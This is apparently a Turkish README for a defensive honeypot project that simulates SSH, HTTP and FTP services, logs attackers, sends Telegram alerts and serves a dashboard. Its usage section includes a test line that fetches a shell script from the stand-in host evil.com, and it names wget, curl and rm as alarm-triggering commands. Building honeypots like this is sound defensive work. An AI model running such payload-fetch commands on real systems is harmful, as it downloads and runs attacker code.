# Honeypot — Siber Saldırı Tuzağı

Modern, katmanlı bir honeypot sistemi. SSH, HTTP ve FTP simülatörleri, gerçek zamanlı Telegram bildirimleri, interaktif dashboard ve Docker desteği ile gelir.

---

## İçindekiler

- [Nedir Bu?](#nedir-bu)
- [Mimari](#mimari)
- [Özellikler](#özellikler)
- [Kurulum](#kurulum)
  - [Docker ile (Önerilen)](#docker-ile-önerilen)
  - [Manuel Kurulum](#manuel-kurulum)
- [Yapılandırma](#yapılandırma)
- [Kullanım](#kullanım)
- [Dashboard](#dashboard)
- [API](#api)
- [Proje Yapısı](#proje-yapısı)
- [Güvenlik Uyarıları](#güvenlik-uyarıları)

---

## Nedir Bu?

Honeypot, saldırganları tuzağa düşürmek için kullanılan sahte bir sistemdir. Gerçek sunucularınızın yanına yerleştirilir. Saldırganlar bu sahte sisteme saldırırken siz onları izler, hareketlerini kaydeder ve gerçek tehditler hakkında istihbarat toplarsınız.

Bu proje dört katmandan oluşur:

```
Saldırgan
    │
    ▼
┌─────────────────────────────┐
│  Sahte Servisler            │  SSH / HTTP / FTP simülatörleri
│  port 2222 / 8080 / 2121    │
└─────────────┬───────────────┘
              │
              ▼
┌─────────────────────────────┐
│  Loglama Katmanı            │  Her şeyi kaydeder
│  Event Logger + GeoIP       │  IP → Ülke bilgisi
└─────────────┬───────────────┘
              │
              ▼
┌─────────────────────────────┐
│  Alert Engine               │  Telegram bildirimleri
│  Brute force / Tehlikeli    │  Anlık uyarılar
└─────────────┬───────────────┘
              │
              ▼
┌─────────────────────────────┐
│  Analiz Katmanı             │  SQLite veritabanı
│  FastAPI + Dashboard        │  İnteraktif görselleştirme
└─────────────────────────────┘
```

---

## Mimari

### Katman 1 — Sahte Servisler

Her servis bağımsız bir asyncio process olarak çalışır. Biri çökerse diğerleri etkilenmez.

**SSH Simülatörü (port 2222)**
- Gerçek bir SSH sunucusu gibi davranır
- Kullanıcı adı ve şifre denemeleri kaydedilir
- 3 başarısız denemeden sonra saldırganı sahte bir shell'e alır
- Shell'de yazılan her komut kaydedilir
- `wget`, `curl`, `rm` gibi tehlikeli komutlar anında alarm tetikler

**HTTP Simülatörü (port 8080)**
- `/admin`, `/wp-login.php`, `/phpmyadmin`, `/.env` gibi popüler hedeflere sahte yanıtlar döner
- POST isteklerindeki form verileri (kullanıcı adı/şifre) kaydedilir
- User-Agent bilgisi ile hangi araçların kullanıldığı tespit edilir

**FTP Simülatörü (port 2121)**
- Sahte dosya listesi sunar (`passwords.txt`, `backup.zip`, `database.sql`)
- Dosya indirme girişimleri yüksek öncelikli alarm üretir
- Kullanıcı adı/şifre kombinasyonları kaydedilir

### Katman 2 — Veritabanı

SQLite tabanlı, asyncio uyumlu veri katmanı.

| Tablo | İçerik |
|-------|--------|
| `connections` | Her bağlantı: IP, port, protokol, ülke, koordinat, süre |
| `credentials` | Denenen kullanıcı adı/şifre kombinasyonları |
| `commands` | Sahte shell'e yazılan komutlar |
| `http_requests` | HTTP istekleri: method, path, headers, body |
| `alerts` | Tetiklenen alarmlar ve bildirimleri |

### Katman 3 — Alert Engine

Belirli eşikler aşıldığında Telegram üzerinden anlık bildirim gönderir.

- Tehlikeli komut tespit edildiğinde
- Hassas dosyaya erişim denemesinde (`/.env`, `/config.php`)
- Brute force saldırısı algılandığında
- Yeni IP bağlandığında

### Katman 4 — Analiz

**FastAPI (port 5000):** Veritabanını sorgulayan REST API. Dashboard bu API üzerinden beslenir.

**Dashboard (port 8888):** Gerçek zamanlı görselleştirme. 10 saniyede bir otomatik güncellenir.

---

## Özellikler

- ✅ SSH, HTTP, FTP honeypot simülatörleri
- ✅ asyncio tabanlı — aynı anda yüzlerce bağlantıyı işler
- ✅ GeoIP — saldırganın ülke ve şehir bilgisi
- ✅ Telegram anlık bildirimleri
- ✅ İnteraktif web dashboard
- ✅ Dünya haritasında saldırı görselleştirme
- ✅ Saat bazlı saldırı yoğunluğu grafiği
- ✅ En çok denenen şifre ve kullanıcı adı listeleri
- ✅ REST API ile programatik erişim
- ✅ Docker desteği — tek komutla çalışır
- ✅ SQLite veritabanı — kurulum gerektirmez

---

## Ekran Görüntüleri

![Dashboard 1](assets/dashboard1.png)
![Dashboard 2](assets/dashboard2.png)

---

## Kurulum

### Docker ile (Önerilen)

En kolay yöntem. Python veya başka bir şey kurmanıza gerek yoktur.

**Gereksinimler:**
- Docker Desktop (Windows/macOS) → [docker.com/get-started](https://docker.com/get-started)
- Docker Engine (Linux) → [docs.docker.com/engine/install](https://docs.docker.com/engine/install)

**Adımlar:**

```bash
# 1. Projeyi klonla
git clone https://github.com/KULLANICI_ADIN/honeypot.git
cd honeypot

# 2. Telegram bot bilgilerini ayarla (opsiyonel, aşağıya bakın)
nano logger/alert_engine.py

# 3. Başlat
docker compose up

# 4. Tarayıcıda aç
# http://localhost:8888
```

Durdurmak için:
```bash
docker compose down
```

Arka planda çalıştırmak için:
```bash
docker compose up -d
```

---

### Manuel Kurulum

**Gereksinimler:**
- Python 3.11+
- Linux veya WSL (Windows Subsystem for Linux)

**Adımlar:**

```bash
# 1. Projeyi klonla
git clone https://github.com/KULLANICI_ADIN/honeypot.git
cd honeypot

# 2. Sanal ortam oluştur
python3 -m venv venv
source venv/bin/activate

# 3. Bağımlılıkları kur
pip install -r requirements.txt

# 4. SSH host key oluştur
python3 -c "
import paramiko
key = paramiko.RSAKey.generate(2048)
key.write_private_key_file('server.key')
print('Host key oluşturuldu')
"

# 5. Telegram bot bilgilerini ayarla (opsiyonel)
nano logger/alert_engine.py

# 6. Başlat
python3 main.py
```

---

## Yapılandırma

### Telegram Bildirimleri

Telegram bildirimleri için bir bot oluşturmanız gerekir.

**Bot oluşturma:**
1. Telegram'da `@BotFather`'a gidin
2. `/newbot` yazın ve talimatları izleyin
3. Size verilen token'ı kopyalayın

**Chat ID bulma:**
1. Botunuza herhangi bir mesaj gönderin
2. Şu adresi tarayıcıda açın:
   ```
   https://api.telegram.org/botTOKEN/getUpdates
   ```
3. `"id"` değerini kopyalayın

**Yapılandırma:**

`logger/alert_engine.py` dosyasını açın:

```python
TELEGRAM_TOKEN = "buraya_token_yazin"
TELEGRAM_CHAT_ID = "buraya_chat_id_yazin"
```

### Port Değiştirme

Varsayılan portları değiştirmek için ilgili dosyadaki `PORT` değişkenini güncelleyin:

| Servis | Dosya | Değişken |
|--------|-------|----------|
| SSH | `services/ssh_sim.py` | `PORT = 2222` |
| HTTP | `services/http_sim.py` | `PORT = 8080` |
| FTP | `services/ftp_sim.py` | `PORT = 2121` |
| API | `api/main.py` | `port=5000` |
| Dashboard | `main.py` | `8888` |

`docker-compose.yml` dosyasında da port eşlemelerini güncellemeyi unutmayın.

### Brute Force Eşiği

`logger/alert_engine.py` dosyasında:

```python
BRUTE_FORCE_LIMIT = 5   # 60 saniyede kaç bağlantı alarm tetikler
```

---

## Kullanım

Sistem başladıktan sonra portları dinlemeye başlar. Test etmek için:

**SSH testi:**
```bash
ssh root@localhost -p 2222
# Birkaç farklı şifre deneyin
# 3. denemede sahte shell açılır
# wget http://evil.com/shell.sh yazarak alarm tetikleyin
```

**HTTP testi:**
```bash
curl http://localhost:8080/admin
curl http://localhost:8080/.env
curl -X POST http://localhost:8080/login -d "username=admin&password=123456"
```

**FTP testi:**
```bash
ftp localhost 2121
# Kullanıcı adı: admin
# Şifre: herhangi bir şey
# ls komutu ile dosyaları listeleyin
# get passwords.txt ile indirme denemesi yapın
```

---

## Dashboard

Tarayıcıda `http://localhost:8888` adresini açın.

Dashboard her 10 saniyede bir otomatik güncellenir ve şunları gösterir:

- **Toplam bağlantı, şifre denemesi, komut ve alarm sayısı**
- **Saat bazlı saldırı yoğunluğu grafiği**
- **En çok denenen şifreler**
- **En aktif saldırgan IP'leri**
- **Tehlikeli komutlar**
- **Son alarmlar**
- **Dünya haritasında saldırı noktaları**

---

## API

FastAPI otomatik dokümantasyon için `http://localhost:5000/docs` adresini açın.

| Endpoint | Açıklama |
|----------|----------|
| `GET /api/stats` | Genel istatistikler |
| `GET /api/connections` | Son bağlantılar |
| `GET /api/top-passwords` | En çok denenen şifreler |
| `GET /api/top-usernames` | En çok denenen kullanıcı adları |
| `GET /api/top-ips` | En aktif saldırgan IP'leri |
| `GET /api/top-paths` | En çok taranan HTTP path'leri |
| `GET /api/dangerous-commands` | Tehlikeli komutlar |
| `GET /api/hourly` | Saat bazlı aktivite |
| `GET /api/alerts` | Alarmlar |
| `GET /api/countries` | Ülke bazlı dağılım |
| `GET /api/map-points` | Harita koordinatları |

**Örnek:**
```bash
curl http://localhost:5000/api/stats
curl http://localhost:5000/api/top-passwords?limit=10
```

---

## Proje Yapısı

```
honeypot/
├── main.py                    # Ana başlatıcı — tüm servisleri başlatır
├── Dockerfile                 # Docker image tanımı
├── docker-compose.yml         # Docker Compose yapılandırması
├── requirements.txt           # Python bağımlılıkları
├── server.key                 # SSH host key (otomatik oluşturulur)
│
├── services/
│   ├── ssh_sim.py             # SSH honeypot simülatörü (port 2222)
│   ├── http_sim.py            # HTTP honeypot simülatörü (port 8080)
│   └── ftp_sim.py             # FTP honeypot simülatörü (port 2121)
│
├── db/
│   ├── schema.sql             # Veritabanı şeması
│   ├── db_manager.py          # Veritabanı işlemleri
│   └── honeypot.db            # SQLite veritabanı (otomatik oluşturulur)
│
├── logger/
│   ├── alert_engine.py        # Telegram alarm sistemi
│   └── geoip.py               # IP → Konum bilgisi
│
├── api/
│   └── main.py                # FastAPI REST API (port 5000)
│
└── dashboard/
    └── index.html             # Web dashboard (port 8888)
```

---

## Güvenlik Uyarıları

> ⚠️ Bu sistem eğitim ve araştırma amaçlıdır.

**Kritik kurallar:**

1. **İzolasyon zorunludur.** Honeypot'u gerçek ağınızdan ayırın. Ayrı bir VLAN veya VM kullanın. Saldırgan sistemi ele geçirip pivot attack ile gerçek ağınıza geçebilir.

2. **Logları ayrı makinede saklayın.** Saldırgan honeypot sunucusuna erişirse izlerini silebilir. Logları uzak bir makineye gönderin.

3. **Yasal sorumluluk.** Honeypot'unuza bağlanan saldırganların verilerini toplamak yasal yükümlülükler doğurabilir. Bulunduğunuz ülkenin yasalarını kontrol edin.

4. **İnternete açmadan önce düşünün.** Bu sistemi internete açık bir sunucuya kurmadan önce güvenlik önlemlerini alın. Gerçek saldırılar beklenenden çok daha yoğun olabilir.

5. **Varsayılan portları değiştirin.** Özellikle SSH için 2222 yerine başka bir port kullanın.

---

## Lisans

MIT License — özgürce kullanabilir, değiştirebilir ve dağıtabilirsiniz.

---

## Katkı

Pull request'ler memnuniyetle karşılanır. Büyük değişiklikler için önce bir issue açın.
